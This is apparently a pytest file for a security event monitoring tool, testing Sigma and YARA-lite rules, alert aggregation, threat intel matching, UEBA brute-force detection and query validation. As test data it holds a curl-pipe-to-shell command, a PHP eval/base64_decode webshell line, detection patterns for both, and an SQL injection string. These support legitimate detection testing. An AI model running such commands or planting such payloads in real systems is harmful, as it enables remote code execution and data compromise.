"""Sigma / YARA engine, aggregations, threat intel on ingest, UEBA and plain-English queries."""
import pytest

from app import nlquery, sigma, threatintel, ueba
from app.db import now, set_setting
from conftest import ts


def test_sigma_fixtures_pass():
    res = sigma.self_test()
    assert res["ok"], res["detail"]


def test_condition_parser_and_modifiers():
    rule = sigma.parse_yaml("""title: t
detection:
  sel:
    message|contains|all: ['curl', '| sh']
  ip_filter:
    src_ip|cidr: 10.0.0.0/8
  condition: sel and not ip_filter
""")[0]
    pred, fields, _ = sigma.compile_rule(rule)
    row = lambda **k: sigma.event_doc({"id": 1, "title": "", "message": "", "source_ip": "", "username": "", "evidence_ref": "{}", **k})  # noqa: E731
    assert pred(row(message="bash -c 'curl http://x | sh'", source_ip="203.0.113.1"))
    assert not pred(row(message="bash -c 'curl http://x | sh'", source_ip="10.1.1.1"))
    assert not pred(row(message="curl only", source_ip="203.0.113.1"))
    assert set(fields) == {"message", "src_ip"}


@pytest.mark.parametrize("cond,err", [
    ("sel | near other", "Cannot read the aggregation"),
    ("sel | count() > 5 | count() > 2", "Only one aggregation"),
    ("sel | sum() > 5", "needs a field"),
])
def test_bad_aggregations_rejected(cond, err):
    rule = sigma.parse_yaml(f"title: t\ndetection:\n  sel:\n    a: b\n  condition: {cond}\n")[0]
    with pytest.raises(sigma.SigmaError, match=err):
        sigma.compile_rule(rule)


def test_timeframe_parsing():
    assert sigma.parse_timeframe("10m") == 600
    assert sigma.parse_timeframe("2h") == 7200
    assert sigma.parse_timeframe(None) == sigma.DEFAULT_TIMEFRAME
    with pytest.raises(sigma.SigmaError):
        sigma.parse_timeframe("forever")


def test_aggregation_rule_runs_live_and_fires_once_per_window(conn, ingest):
    attacker, other = "203.0.113.77", "203.0.113.78"
    text = """title: CI brute force by source
id: ci-agg-1
level: high
detection:
  sel:
    event_type: authentication_failure
  timeframe: 10m
  condition: sel | count() by src_ip >= 4
"""
    rid = sigma.import_rules(conn, text, "ci")[0]["id"]
    for k in range(6):
        ingest(source="wazuh", source_ip=attacker, event_type="authentication_failure", title=f"Failed password {k}", timestamp=ts(minutes=8 - k))
    for k in range(2):
        ingest(source="wazuh", source_ip=other, event_type="authentication_failure", title="Failed password", timestamp=ts(minutes=5 - k))
    sigma.run_rules(conn)
    alerts = conn.execute("SELECT * FROM events WHERE source = 'sigma' AND rule_id = 'sigma:ci-agg-1'").fetchall()
    assert len(alerts) == 1, [a["title"] for a in alerts]
    assert alerts[0]["source_ip"] == attacker and "count() = 4" in alerts[0]["title"]
    sigma.run_rules(conn)  # nothing new: no re-alert
    assert conn.execute("SELECT COUNT(*) FROM events WHERE source = 'sigma' AND rule_id = 'sigma:ci-agg-1'").fetchone()[0] == 1
    assert conn.execute("SELECT hits FROM detection_rules WHERE id = ?", (rid,)).fetchone()[0] == 1


def test_aggregation_backtest_reports_alerts_not_raw_matches(conn, ingest):
    for k in range(5):
        ingest(source="snort", source_ip="192.0.2.50", event_type="port_scan", title="scan", timestamp=ts(minutes=30 - k))
    bt = sigma.backtest(conn, """title: scan burst
detection:
  sel:
    event_type: port_scan
  timeframe: 1h
  condition: sel | count() by src_ip > 3
""")
    assert bt["aggregation"]["events_matched"] >= 5
    assert bt["matches"] >= 1 and "count() =" in bt["sample"][0]["title"]


def test_plain_sigma_runs_incrementally(conn, ingest):
    rid = sigma.import_rules(conn, "title: CI webshell\nid: ci-ws\ndetection:\n  sel:\n    message|contains: 'eval(base64_decode'\n  condition: sel\n", "ci")[0]["id"]
    ingest(source="openappsec", title="POST /upload.php", message="<?php eval(base64_decode($_POST[x])); ?>", source_ip="198.18.5.5")
    assert sigma.run_rules(conn)["matches"] >= 1
    assert sigma.run_rules(conn)["matches"] == 0
    assert conn.execute("SELECT hits FROM detection_rules WHERE id = ?", (rid,)).fetchone()[0] == 1


def test_yara_lite(conn):
    out = sigma.import_rules(conn, 'rule ci_php_shell { strings: $a = "eval(" nocase $b = "base64_decode(" condition: all of them }', "ci")
    assert out[0]["name"] == "ci_php_shell"


def test_threat_intel_match_on_ingest(conn, ingest):
    conn.execute("INSERT OR REPLACE INTO ioc_watchlist (kind, value, source, confidence, tags, enabled, created_by, created_at) VALUES ('ip', '198.51.100.250', 'ci-feed', 95, 'c2', 1, 'ci', ?)", (now(),))
    conn.execute("INSERT OR REPLACE INTO ioc_watchlist (kind, value, source, confidence, tags, enabled, created_by, created_at) VALUES ('cidr', '192.0.2.128/25', 'ci-drop', 90, '', 1, 'ci', ?)", (now(),))
    threatintel._INDEX.clear()
    assert threatintel.lookup_ip("192.0.2.200")["indicator"] == "192.0.2.128/25"
    assert threatintel.lookup_ip("192.0.2.1") is None
    ingest(source="wazuh", source_ip="198.51.100.250", title="sshd failed")
    hit = conn.execute("SELECT * FROM events WHERE source = 'threatintel' AND source_ip = '198.51.100.250'").fetchone()
    assert hit and hit["incident_id"]


def test_ueba_bruteforce_then_success(conn, ingest):
    set_setting(conn, "ueba_config", '{"geo_lookup": false, "min_logins": 3}')
    set_setting(conn, "ueba_last_ts", ts(minutes=30))
    for d in range(1, 6):
        ingest(event_type="login_success", title="Accepted publickey for ci-bob", username="ci-bob", source_ip="10.9.9.9", timestamp=ts(days=d))
    for k in range(6):
        ingest(event_type="authentication_failure", title="Failed password for ci-bob", username="ci-bob", source_ip="198.18.0.77", timestamp=ts(minutes=10 - k))
    ingest(event_type="login_success", title="Accepted password for ci-bob", username="ci-bob", source_ip="198.18.0.77", timestamp=ts(minutes=1))
    ueba.analyse(conn)
    kinds = {r["kind"] for r in conn.execute("SELECT kind FROM ueba_findings WHERE entity = 'ci-bob'").fetchall()}
    assert "ueba_bruteforce_success" in kinds


def test_nlquery_rules_and_allow_list(conn):
    r = nlquery.translate(conn, "critical ssh events from 198.51.100.66 in the last 6 hours", "ci", use_ai=False)
    assert r["filters"] == {"source_ip": "198.51.100.66", "min_severity": 9, "q": "ssh", "hours": 6}
    bad = nlquery.validate({"q": "x%' OR 1=1 --", "source": "DROP TABLE", "min_severity": "99", "source_ip": "nope", "hours": -5}, ["wazuh"], [])
    assert bad == {"q": "x ' OR 1=1 --"}
